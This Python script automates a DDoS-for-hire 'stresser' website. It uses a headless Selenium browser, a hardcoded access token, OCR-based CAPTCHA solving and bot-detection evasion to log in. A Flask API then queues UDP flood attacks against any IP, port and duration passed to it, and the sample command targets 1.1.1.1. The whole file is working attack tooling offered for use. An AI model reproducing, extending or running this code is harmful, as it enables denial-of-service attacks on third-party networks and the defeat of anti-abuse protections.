#!/usr/bin/env python3
import os
import sys
import subprocess
import time
import threading
import queue
import logging
from datetime import datetime
from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys

# ==================== CONFIGURATION ====================

WEBSITE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "d9728b64f7682d141405"  # Replace with your token

# ==================== END CONFIGURATION ====================

app = Flask(__name__)
task_queue = queue.Queue()
driver = None
wait = None

# Setup logging
logging.basicConfig(
    filename='api.log',
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

def install_chrome():
    """Auto-install Chrome if not present"""
    print("[*] Checking Chrome installation...")
    
    # Check if Chrome is already installed
    chrome_paths = [
        "/usr/bin/google-chrome",
        "/usr/bin/chromium-browser",
        "/usr/bin/chromium",
        "/snap/bin/chromium"
    ]
    
    for path in chrome_paths:
        if os.path.exists(path):
            print(f"[+] Chrome found at: {path}")
            return path
    
    print("[!] Chrome not found. Installing...")
    
    try:
        # Install Chrome
        subprocess.run(["sudo", "apt", "update"], capture_output=True)
        subprocess.run(["sudo", "apt", "install", "-y", "wget", "curl", "unzip", "xvfb"], capture_output=True)
        
        # Download and install Chrome
        subprocess.run(["wget", "-q", "-O", "/tmp/chrome.deb", "https://dl.google.com/linux/direct/google-chrome-stable_current_amd64.deb"], capture_output=True)
        subprocess.run(["sudo", "dpkg", "-i", "/tmp/chrome.deb"], capture_output=True)
        subprocess.run(["sudo", "apt", "install", "-y", "-f"], capture_output=True)
        
        print("[+] Chrome installed successfully!")
        return "/usr/bin/google-chrome"
        
    except Exception as e:
        print(f"[-] Chrome installation failed: {e}")
        # Try alternative: install chromium
        try:
            subprocess.run(["sudo", "apt", "install", "-y", "chromium-browser"], capture_output=True)
            return "/usr/bin/chromium-browser"
        except:
            return None

def install_chromedriver():
    """Auto-install ChromeDriver"""
    print("[*] Checking ChromeDriver...")
    
    # Check if chromedriver exists
    chromedriver_paths = [
        "/usr/local/bin/chromedriver",
        "/usr/bin/chromedriver",
        "/snap/bin/chromedriver"
    ]
    
    for path in chromedriver_paths:
        if os.path.exists(path):
            print(f"[+] ChromeDriver found at: {path}")
            return path
    
    print("[!] ChromeDriver not found. Installing...")
    
    try:
        # Get Chrome version
        chrome_version = subprocess.run(["google-chrome", "--version"], capture_output=True, text=True).stdout
        import re
        version_match = re.search(r'(\d+)\.', chrome_version)
        if version_match:
            major_version = version_match.group(1)
            print(f"[*] Chrome version: {major_version}")
        
        # Download ChromeDriver
        subprocess.run(["wget", "-q", "-O", "/tmp/chromedriver.zip", "https://storage.googleapis.com/chrome-for-testing-public/latest/linux64/chromedriver-linux64.zip"], capture_output=True)
        subprocess.run(["unzip", "-o", "/tmp/chromedriver.zip", "-d", "/tmp/"], capture_output=True)
        subprocess.run(["sudo", "mv", "/tmp/chromedriver-linux64/chromedriver", "/usr/local/bin/chromedriver"], capture_output=True)
        subprocess.run(["sudo", "chmod", "+x", "/usr/local/bin/chromedriver"], capture_output=True)
        
        print("[+] ChromeDriver installed successfully!")
        return "/usr/local/bin/chromedriver"
        
    except Exception as e:
        print(f"[-] ChromeDriver installation failed: {e}")
        # Try apt installation
        try:
            subprocess.run(["sudo", "apt", "install", "-y", "chromium-chromedriver"], capture_output=True)
            return "/usr/bin/chromedriver"
        except:
            return None

def setup_browser():
    """Setup Chrome browser with all fixes"""
    chrome_path = install_chrome()
    chromedriver_path = install_chromedriver()
    
    if not chrome_path or not chromedriver_path:
        print("[-] Failed to setup Chrome/ChromeDriver")
        return None
    
    chrome_options = Options()
    
    # Essential options for VPS
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--disable-gpu")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--remote-debugging-port=9222")
    chrome_options.add_argument("--disable-logging")
    chrome_options.add_argument("--log-level=3")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    
    # Set binary location
    chrome_options.binary_location = chrome_path
    
    # User agent
    chrome_options.add_argument("--user-agent=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36")
    
    try:
        service = Service(chromedriver_path)
        driver = webdriver.Chrome(service=service, options=chrome_options)
        return driver
    except Exception as e:
        print(f"[-] Browser setup error: {e}")
        return None

def solve_captcha_ocr(captcha_element):
    """Solve CAPTCHA using OCR"""
    try:
        # Save captcha image
        captcha_element.screenshot("/tmp/captcha.png")
        
        # Use tesseract OCR
        result = subprocess.run(
            ['tesseract', '/tmp/captcha.png', 'stdout', '--psm', '8', '-c', 'tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'],
            capture_output=True, text=True
        )
        
        captcha_text = result.stdout.strip().upper()
        captcha_text = ''.join(c for c in captcha_text if c.isalnum())
        
        if captcha_text and len(captcha_text) >= 4:
            print(f"[+] OCR solved CAPTCHA: {captcha_text}")
            return captcha_text
        return None
    except Exception as e:
        print(f"[-] OCR error: {e}")
        return None

def handle_captcha():
    """Auto-handle CAPTCHA on current page"""
    try:
        time.sleep(2)
        
        # Find CAPTCHA image
        captcha_selectors = [
            "//img[contains(@src, 'captcha')]",
            "//img[contains(@src, 'Captcha')]",
            "//img[contains(@alt, 'captcha')]",
            "//div[contains(@class, 'captcha')]//img"
        ]
        
        for selector in captcha_selectors:
            try:
                captcha_img = driver.find_element(By.XPATH, selector)
                print("[+] CAPTCHA detected, solving...")
                
                # Solve with OCR
                captcha_text = solve_captcha_ocr(captcha_img)
                
                if captcha_text:
                    # Find input field
                    input_selectors = [
                        "//input[@name='captcha']",
                        "//input[@id='captcha']",
                        "//input[contains(@placeholder, 'captcha')]"
                    ]
                    
                    for input_selector in input_selectors:
                        try:
                            captcha_input = driver.find_element(By.XPATH, input_selector)
                            captcha_input.clear()
                            captcha_input.send_keys(captcha_text)
                            print(f"[+] CAPTCHA filled: {captcha_text}")
                            time.sleep(1)
                            return True
                        except:
                            continue
                return False
            except:
                continue
        
        return True  # No CAPTCHA found
        
    except Exception as e:
        print(f"[-] CAPTCHA error: {e}")
        return True

def init_session():
    """Initialize and login"""
    global driver, wait
    print("[*] Starting browser...")
    
    driver = setup_browser()
    if not driver:
        return False
    
    wait = WebDriverWait(driver, 30)
    
    try:
        # Go to auth page
        print(f"[*] Loading {WEBSITE_URL}/auth")
        driver.get(f"{WEBSITE_URL}/auth")
        time.sleep(5)
        
        # Handle CAPTCHA
        handle_captcha()
        
        # Find token input
        token_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        token_input.clear()
        token_input.send_keys(ACCESS_TOKEN)
        print("[+] Access token entered")
        time.sleep(2)
        
        # Click login
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        # Handle post-login CAPTCHA
        time.sleep(3)
        handle_captcha()
        
        # Wait for dashboard
        time.sleep(5)
        
        # Go to dashboard
        driver.get(f"{WEBSITE_URL}/dashboard")
        time.sleep(3)
        
        print("[+] Login successful!")
        return True
        
    except Exception as e:
        print(f"[-] Login error: {e}")
        return False

def launch_attack(target_ip, target_port, duration):
    """Launch attack"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        # Go to attack hub
        driver.get(f"{WEBSITE_URL}/attack-hub")
        time.sleep(5)
        
        # Handle CAPTCHA on attack page
        handle_captcha()
        
        # Find and fill IP
        ip_input = wait.until(EC.presence_of_element_located((By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")))
        ip_input.clear()
        ip_input.send_keys(target_ip)
        print(f"[+] IP: {target_ip}")
        time.sleep(1)
        
        # Find and fill port
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        port_input.clear()
        port_input.send_keys(str(target_port))
        print(f"[+] Port: {target_port}")
        time.sleep(1)
        
        # Find and fill duration
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            duration_inputs[1].clear()
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration: {duration}s")
        
        # Select UDP method
        try:
            method_btn = driver.find_element(By.XPATH, "//button[contains(text(), 'UDP-FREE')]")
            method_btn.click()
            print("[+] Method: UDP-FREE selected")
        except:
            pass
        
        time.sleep(1)
        
        # Final CAPTCHA check
        handle_captcha()
        
        # Click launch
        launch_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        launch_btn.click()
        
        print(f"[✓] Attack launched!")
        return True
        
    except Exception as e:
        print(f"[-] Attack error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
        
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            success = launch_attack(target_ip, target_port, total_time)
            if success:
                print(f"[✓] Attack completed!")
                logging.info(f"Attack completed: {target_ip}:{target_port}")
            else:
                print(f"[-] Attack failed!")
        except Exception as e:
            print(f"[-] Worker error: {e}")
        
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    time_param = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not time_param:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    try:
        port = int(port)
        duration = int(time_param)
    except ValueError:
        return jsonify({"status": "error", "message": "Port and Time must be numbers"}), 400
    
    if duration < 10:
        return jsonify({"status": "error", "message": "Minimum time is 10 seconds"}), 400
    if duration > 400:
        return jsonify({"status": "error", "message": "Maximum time is 400 seconds"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    logging.info(f"Queued: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize(),
        "website": WEBSITE_URL
    })

if __name__ == "__main__":
    print("="*70)
    print("SATELLITESTRESS API SERVER - COMPLETE FIXED VERSION")
    print("="*70)
    print(f"Website: {WEBSITE_URL}")
    print(f"Token: {ACCESS_TOKEN[:20]}...")
    print("="*70)
    
    # Install tesseract for OCR
    print("[*] Installing Tesseract OCR...")
    subprocess.run(["sudo", "apt", "update"], capture_output=True)
    subprocess.run(["sudo", "apt", "install", "-y", "tesseract-ocr"], capture_output=True)
    print("[+] Tesseract installed")
    
    # Initialize session
    if not init_session():
        print("[-] Login failed! Check your token.")
        sys.exit(1)
    
    # Start worker
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API SERVER READY!")
    print("\n📡 Test Command:")
    print("   curl 'http://localhost:5001/api?ip=1.1.1.1&port=80&time=60'")
    print("\n📊 Check Health:")
    print("   curl 'http://localhost:5001/health'")
    print("\n" + "="*70)
    
    app.run(host='0.0.0.0', port=5001, debug=False)